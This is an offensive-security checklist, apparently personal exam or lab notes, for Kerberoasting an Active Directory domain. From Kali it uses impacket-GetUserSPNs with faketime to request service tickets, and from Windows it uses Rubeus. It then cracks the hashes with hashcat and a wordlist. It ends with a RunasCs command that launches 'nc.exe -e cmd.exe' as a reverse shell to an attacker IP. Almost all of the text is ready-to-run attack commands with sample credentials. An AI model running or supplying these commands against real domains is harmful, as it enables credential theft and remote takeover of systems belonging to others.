
- From Kali
	- Fake Time
		- [ ] `ntpdate -q 192.168.207.70`
		- [ ] `faketime "2026-08-26 09:35:01" impacket-GetUserSPNs -request -dc-ip 192.168.207.70 corp.com/jeff:HenchmanPutridBonbon11 -outputfile hashes.kerberoast`
		- [ ] If impacket-GetUserSPNs returns the error "KRB_AP_ERR_SKEW (Clock skew too great)" add fake time
	- [ ] `impacket-GetUserSPNs -no-preauth <no-preauth-user> <domain>/ -usersfile user.txt -request -dc-ip <dc-ip>`
	- [ ] `impacket-GetUserSPNs -request -dc-ip <dc-ip> <domain>/<username>[:<password> | -hashes <LM:NT>]`

- From Windows
	- Case-1  
		- [ ] `.\Rubeus.exe kerberoast /nowrap`
		- [ ] `.\Rubeus.exe kerberoast /outfile:hashes.kerberoast`
		- [ ] `hashcat <hash-file> --identify`
		- [ ] `sudo hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule --force`		
	- Case-2
		- [ ] `.\Rubeus.exe kerberoast /nowrap`
		- [ ] `.\Rubeus.exe kerberoast /outfile:hashes.kerberoast`
		- [ ] `hashcat <hash-file> --identify`
		- [ ] crack
		- [ ] `. ./Invoke-RunasCs.ps1`
		- [ ] `Invoke-RunasCs -Username "svc_mssql" -Password "trustno1" -Command "C:\Users\Public\nc.exe -e cmd.exe <Attacker-IP> <Port>"`

	